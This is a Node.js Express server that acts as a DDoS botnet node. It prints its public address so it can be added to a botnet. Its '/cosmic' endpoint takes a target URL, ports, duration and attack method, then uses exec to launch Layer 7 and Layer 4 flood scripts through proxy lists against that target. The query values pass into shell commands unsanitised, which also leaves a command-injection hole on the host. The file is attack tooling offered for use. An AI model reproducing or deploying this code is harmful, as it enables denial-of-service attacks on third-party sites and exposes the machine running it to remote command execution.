const express = require('express');
const { exec } = require('child_process');
const url = require('url');

const app = express();
const port = process.env.PORT || process.env.SERVER_PORT || 5032;
async function fetchData() {
const response = await fetch('https://httpbin.org/get');
const data = await response.json();
console.log(`Copy This Add To Botnet -> http://${data.origin}:${port}`);
return data
}

app.get('/cosmic', (req, res) => {
  const { target, ports, time, methods } = req.query;
  const sikat = new url.URL(target);
  const slurp = sikat.hostname
res.status(200).json({
    message: 'API request received. Executing script shortly.',
    target,
    ports,
    time,
    methods
  });

if (methods === 'flood') { //L7
    console.log(`recieved`)
    exec(`node ./lib/cache/flood.js ${target} ${time} 8 64 proxy.txt`);
} else if (methods === 'tls') {
    console.log(`recieved`)
    exec(`node ./lib/cache/tls.js ${target} ${time} 8 64 proxy.txt`);
} else if (methods === 'bypass') {
    console.log(`recieved`)
    exec(`node ./lib/cache/bypass.js ${target} ${time} 8 64 proxy.txt`);
} else if (methods === 'rain') {
    console.log(`recieved`)
    exec(`node ./lib/cache/rain.js ${target} ${time} 0 0 proxy.txt`); //cooming soon
} else if (methods === 'slash') {
    console.log(`recieved`)
    exec(`node ./lib/cache/slash.js ${target} ${time} 8 64 proxy.txt`);
} else if (methods === 'nulst') {
    console.log(`recieved`)
    exec(`node ./lib/cache/nulst.js ${target} ${time} 0 0 proxy.txt`); //cooming soon
} else if (methods === 'x7') {
    console.log(`recieved`)
    exec(`node ./lib/cache/x7.js ${target} ${time} 8 64 proxy.txt`);
} else if (methods === 'ack') { //L4
    console.log(`recieved`)
    exec(`node ./lib/cache/ack.js ${target} ${ports} ${time} proxy.txt`);
} else {}
});
app.listen(port, () => {
fetchData()
});
